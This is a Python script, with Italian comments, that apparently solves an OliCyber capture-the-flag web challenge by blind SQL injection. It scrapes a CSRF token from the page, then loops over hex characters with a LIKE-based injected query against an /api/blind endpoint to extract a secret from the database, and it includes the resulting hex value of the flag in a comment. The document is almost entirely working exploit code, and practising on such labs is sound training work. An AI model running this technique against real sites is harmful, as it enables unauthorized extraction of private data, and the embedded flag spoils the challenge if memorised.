# Per ricostruire una richiesta HTTP tramite DevTools:
# 1. Aprire F12 -> Network -> Fetch/XHR.
# 2. Eseguire l'azione sul sito (es. compilare il box e premere Invia).
# 3. Selezionare la richiesta generata e controllare:
#    - Request URL: endpoint a cui inviare la richiesta.
#    - Request Method: GET o POST.
#    - Payload: parametri inviati (JSON, Form Data, ecc.).
#    - Request Headers: eventuali header necessari (es. token CSRF).
# 4. Controllare Response per capire il formato della risposta.
# 5. Se è presente un token CSRF, cercare nei DevTools come viene
#    recuperato (HTML, cookie o JavaScript) e come viene inviato.
# 6. Replicare la richiesta in Python con requests, mantenendo cookie
#    e sessione tramite requests.Session().

import requests
import re

class Inj:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.session = requests.Session()

        response = self.session.get(self.url)

        match = re.search(
            r"csrf_token\s*=\s*'([^']+)'",
            response.text
        )

        if not match:
            raise Exception("Token CSRF non trovato")

        self.csrf_token = match.group(1)

    def blind(self, payload):
        response = self.session.post(
            self.url + "/api/blind",
            json={"query": payload},
            headers={"X-CSRFToken": self.csrf_token},
        )

        print("Status:", response.status_code)
        print("URL:", response.url)
        print("Risposta:", response.text)

        data = response.json()
        return data["result"], data["sql_error"]

inj = Inj("http://web-17.challs.olicyber.it")

print("Sessione inizializzata!")
print("Token CSRF:", inj.csrf_token)
print("Cookie:", inj.session.cookies.get_dict())

dictionary = '0123456789abcdef'
result = ''

while True:
    for c in dictionary:
        question = f"1' and (select 1 from secret where HEX(asecret) LIKE '{result+c}%')='1"
        response, error = inj.blind(question)
        if response == 'Success': 
            result += c
            print(result)
            break
    else:
        break

flag = bytes.fromhex(result).decode("utf-8")    # valore dopo ciclo 666c61677b415f626c316e64795f666c34677d

print(flag)